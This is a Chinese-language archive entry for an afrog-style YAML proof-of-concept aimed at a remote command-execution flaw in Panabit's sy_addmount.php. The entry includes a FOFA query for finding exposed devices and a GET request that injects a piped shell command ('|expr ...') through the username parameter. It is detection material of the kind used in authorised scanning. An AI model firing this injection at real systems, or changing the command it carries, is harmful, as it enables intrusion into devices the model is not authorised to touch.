---
title: 'panabit-syaddmount-command-exec: Panabit Syaddmount RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit Syaddmount
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-syaddmount-command-exec.yaml
biupoc_url: https://poc.biu.life/ti/djfwSuJfVUDGgfiQDV0RU2HrPxIUWZKcMZChXI8kcURYHBEe61GcoUDg_mz5nnL3-nzPGHvEi8g6R8FaEMqZLd5uG2M
references:
- https://peiqi.wgpsec.org/wiki/iot/Panabit/Panabit%20Panalog%20sy_addmount.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Panabit-Panalog-sy_addmount.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/tzwlhack/Vulnerability/blob/main/Panabit%20%E6%99%BA%E8%83%BD%E5%BA%94%E7%94%A8%E7%BD%91%E5%85%B3%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://mygit.osfipin.com/release/79867534
- https://wiki.hackjie.com/2689.html
- https://zhuanlan.zhihu.com/p/646610392
---

# panabit-syaddmount-command-exec: Panabit Syaddmount RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/djfwSuJfVUDGgfiQDV0RU2HrPxIUWZKcMZChXI8kcURYHBEe61GcoUDg_mz5nnL3-nzPGHvEi8g6R8FaEMqZLd5uG2M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit Syaddmount
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: "panabit" && server=="nginx"

## PoC

```yaml
id: panabit-syaddmount-command-exec

info:
  name: Panabit Syaddmount RCE
  author: xpoc,NoHack
  severity: critical
  verified: true
  description: |-
    fofa: "panabit" && server=="nginx"
  reference:
    - https://blog.csdn.net/weixin_51387754/article/details/121147617
  tags: panabit,rce
  created: 2023/06/22

set:
  r1: randomInt(800000000, 1000000000)
  r2: randomInt(800000000, 1000000000)
rules:
  r0:
    request:
      method: GET
      path: /account/sy_addmount.php?username=|expr%20{{r1}}%20%2B%20{{r2}}
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 + r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_panabit-syaddmount-command-exec-panabit-syaddmount-rce.yaml`](../../pocs/2025/2025_panabit-syaddmount-command-exec-panabit-syaddmount-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-syaddmount-command-exec.yaml
- https://peiqi.wgpsec.org/wiki/iot/Panabit/Panabit%20Panalog%20sy_addmount.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Panabit-Panalog-sy_addmount.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/tzwlhack/Vulnerability/blob/main/Panabit%20%E6%99%BA%E8%83%BD%E5%BA%94%E7%94%A8%E7%BD%91%E5%85%B3%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://mygit.osfipin.com/release/79867534
- https://wiki.hackjie.com/2689.html
- https://zhuanlan.zhihu.com/p/646610392
